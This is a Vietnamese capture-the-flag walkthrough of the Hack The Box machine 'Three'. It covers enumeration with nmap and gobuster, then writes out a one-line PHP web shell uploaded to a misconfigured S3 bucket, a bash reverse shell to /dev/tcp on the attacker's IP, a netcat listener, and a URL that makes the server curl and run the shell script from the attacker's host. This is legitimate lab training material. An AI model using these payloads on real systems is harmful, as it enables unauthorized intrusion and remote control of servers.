<div style="font-size: 18px; line-height: 1.6;">

# Three-HTB

<p align="center">
  <img src="image.png" alt="Three-HTB cover" width="70%" />
</p>

## 1. Dò quét và thu thập thông tin

Scan với `nmap`:

<p align="center">
  <img src="image-1.png" alt="Nmap scan" width="60%" />
</p>

Thấy có 2 dịch vụ là `ssh` và `http` đang mở, thử truy cập vào trang web thông qua trình duyệt thì không thấy nó dẫn tới tên miền của trang web nhưng khi kéo xuống dưới phần contact thì thấy có mục email: `mail@thetoppers.htb`. Chứng tỏ khả năng cao trang web chính có tên miền là `thetoppers.htb`.

<p align="center">
  <img src="image-2.png" alt="Contact email thetoppers.htb" width="60%" />
</p>

Đặt `thetoppers.htb` vào `/etc/hosts` và chạy `gobuster vhost` để tìm subdomain của tên miền này:

```bash
gobuster vhost -u thetoppers.htb -w ./subdomains-top1million-5000.txt -t 50 --ad
# vhost là chức năng tìm kiếm subdomain của host
# wordlist thì sử dụng subdomains-top1million-5000 của seclists để nhanh
# -t là số lượng thread để tăng tốc độ dò
# --ad là hiện domain
```

<p align="center">
  <img src="image-3.png" alt="Gobuster vhost scan" width="60%" />
</p>

Và nó đã hiện ra 1 subdomain dẫn tới `s3.thetoppers.htb`.

> **S3** (viết tắt của *Amazon Simple Storage Service*) là dịch vụ lưu trữ đối tượng (*object storage*) trên đám mây của Amazon Web Services (AWS), cho phép lưu và truy xuất dữ liệu qua internet/API với độ bền thiết kế 99,999999999% (11 số 9).

<p align="center">
  <img src="image-4.png" alt="S3 subdomain" width="60%" />
</p>

---

## 2. Khai thác AWS S3 và lấy Reverse Shell

> **Lưu ý:** Do bị lỗi dẫn tới mất ảnh chụp màn hình nên từ khúc S3 tôi sẽ trình bày bằng lời, mong mọi người thông cảm.

Tiếp theo, ta sử dụng `aws cli` để truy cập vào S3 của trang web.  
Doc: https://docs.aws.amazon.com/cli/v1/userguide/cli-services-s3.html

Ta tạo 1 file `shell.php` như sau:

```php
<?php system($_GET["cmd"]); ?>
```

File này sẽ thực thi lệnh được truyền vào biến `cmd`.

Gửi file này lên S3 bằng lệnh sau:

```bash
aws --endpoint=[http://s3.thetoppers.htb](http://s3.thetoppers.htb) s3 cp shell.php s3://thetoppers.htb
```

Ta tạo 1 file `shell.sh` như sau:

```bash
#!/bin/bash
bash -i >& /dev/tcp/<YOUR_IP_ADDRESS>/1337 0>&1
```

Sau đó chạy 2 lệnh sau trên 2 terminal để tạo kết nối reverse shell và 1 http server trên máy attack:

```bash
nc -nvlp 1337
```

```bash
python3 -m http.server 8000
```

Sau đó truy cập vào đường dẫn sau:

```text
[http://thetoppers.htb/shell.php?cmd=curl%20%3CYOUR_IP_ADDRESS%3E:8000/shell.sh](http://thetoppers.htb/shell.php?cmd=curl%20%3CYOUR_IP_ADDRESS%3E:8000/shell.sh)|bash
```

Chương trình trên máy chủ sẽ chạy file `shell.php` ta đã gửi lên trước, sau đó nó sẽ chạy lệnh được điền trong `cmd` là tải file từ địa chỉ `<IP attack>/shell.sh`, đây là file ghi lệnh kết nối tới reverse shell ở máy attack. Sau đó chạy file bằng lệnh `bash`.

Sau đó ta đã truy cập được vào tài khoản bên máy mục tiêu và có được flag.

</div>